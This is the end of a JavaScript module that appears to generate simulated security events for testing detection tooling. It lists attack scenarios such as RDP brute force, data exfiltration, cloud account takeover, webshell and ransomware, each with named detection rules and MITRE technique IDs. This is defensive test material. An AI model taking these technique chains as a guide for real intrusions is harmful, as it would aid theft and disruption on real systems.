  rdp_bruteforce_persistence: { prep(c) { c.riskUser = c.user; c.riskHost = c.server; }, risk: [R(0.2, 'Threat - Windows RDP Brute Force - Rule', 'medium', ['T1110.003'], ['system']), R(0.5, 'Threat - Successful RDP After Failed Logons - Rule', 'high', ['T1021.001'], ['user', 'system']), R(0.6, 'Threat - Encoded PowerShell Execution - Rule', 'high', ['T1059.001'], ['user', 'system']), R(0.75, 'Threat - New Local Admin Account Created - Rule', 'critical', ['T1136.001'], ['user', 'system']), R(0.95, 'Threat - Scheduled Task Persistence - Rule', 'medium', ['T1053.005'], ['system'])] },
  c2_beaconing: { prep(c) { c.riskUser = c.user; c.riskHost = c.workstation; }, risk: [R(0.05, 'Threat - Suspicious Binary In Public Folder - Rule', 'medium', ['T1036'], ['user', 'system']), R(0.3, 'Threat - DGA-Like NXDOMAIN Burst - Rule', 'medium', ['T1568.002'], ['system']), R(0.9, 'Threat - Periodic Beaconing To Rare Domain - Rule', 'high', ['T1071.001'], ['system'])] },
  data_exfiltration: { prep(c) { c.riskUser = c.user; c.riskHost = c.workstation; }, risk: [R(0.4, 'Threat - Mass SharePoint File Download - Rule', 'high', ['T1530'], ['user']), R(0.6, 'Threat - Password-Protected Archive Created - Rule', 'medium', ['T1560.001'], ['user', 'system']), R(0.9, 'Threat - Large Upload To File-Sharing Site - Rule', 'high', ['T1567.002'], ['user', 'system'])] },
  cloud_account_takeover: { prep(c) { c.riskUser = c.user; c.riskHost = c.workstation; }, risk: [R(0.2, 'Threat - Okta Password Spray - Rule', 'medium', ['T1110.003'], ['user']), R(0.4, 'Threat - Login From New Country After Failures - Rule', 'high', ['T1078.004'], ['user']), R(0.5, 'Threat - MFA Factor Deactivated - Rule', 'high', ['T1556.006'], ['user']), R(0.6, 'Threat - External Mail Forwarding Rule - Rule', 'high', ['T1114.003'], ['user']), R(0.8, 'Threat - AWS Admin Policy Attached - Rule', 'critical', ['T1098'], ['user']), R(0.9, 'Threat - AWS CloudTrail Logging Stopped - Rule', 'critical', ['T1562.008'], ['user'])] },
  web_attack_webshell: { prep(c) { c.riskUser = 'www-data'; c.riskHost = 'web-prod-01'; }, risk: [R(0.2, 'Threat - Web Scanner 404 Burst - Rule', 'low', ['T1595'], ['system']), R(0.5, 'Threat - SQL Injection Attempts - Rule', 'medium', ['T1190'], ['system']), R(0.75, 'Threat - Webshell Upload And Access - Rule', 'critical', ['T1505.003'], ['system']), R(0.95, 'Threat - Web Server User Spawning Shell Commands - Rule', 'high', ['T1059.004'], ['user', 'system'])] },
  ransomware: { prep(c) { c.riskUser = c.adminUser; c.riskHost = c.server; }, risk: [R(0.1, 'Threat - PsExec Service Installed - Rule', 'medium', ['T1569.002'], ['system']), R(0.4, 'Threat - Shadow Copy And Backup Deletion - Rule', 'critical', ['T1490'], ['user', 'system']), R(0.7, 'Threat - Mass File Encryption Activity - Rule', 'critical', ['T1486'], ['system']), R(0.95, 'Threat - Defender Ransomware Alert - Rule', 'critical', ['T1486'], ['system'])] },
};
for (const s of SCENARIOS) { const e = EXTRA[s.name]; if (e) { if (e.prep) s.prep = e.prep; s.risk = e.risk; } }

// ---------------------------------------------------------------- public API
function list() { return SCENARIOS.map(({ name, title, mitre, durationMs }) => ({ name, title, mitre, durationMs })); }
function get(name) { return SCENARIOS.find((s) => s.name === name); }
function names() { return SCENARIOS.map((s) => s.name); }

// Build events for one scenario run that ENDS at endMs (default: now). Returns events sorted by time.
function build(name, opts = {}) {
  const s = get(name);
  if (!s) throw new Error(`unknown scenario "${name}" (known: ${names().join(', ')})`);
  const end = opts.endMs != null ? opts.endMs : Date.now();
  const ctx = makeCtx({ seed: opts.seed, index: opts.index });
  const t0 = end - s.durationMs;
  if (s.prep) s.prep(ctx);
  const events = s.build(ctx, t0).filter((e) => e.time * 1000 <= end + 1000);
  if (opts.risk) for (const re of require('./risk').riskEvents(ctx, s, t0)) events.push(re);
  events.sort((a, b) => a.time - b.time);
  return { scenario: s, events, ctx };
}

module.exports = { SCENARIOS, list, get, names, build };
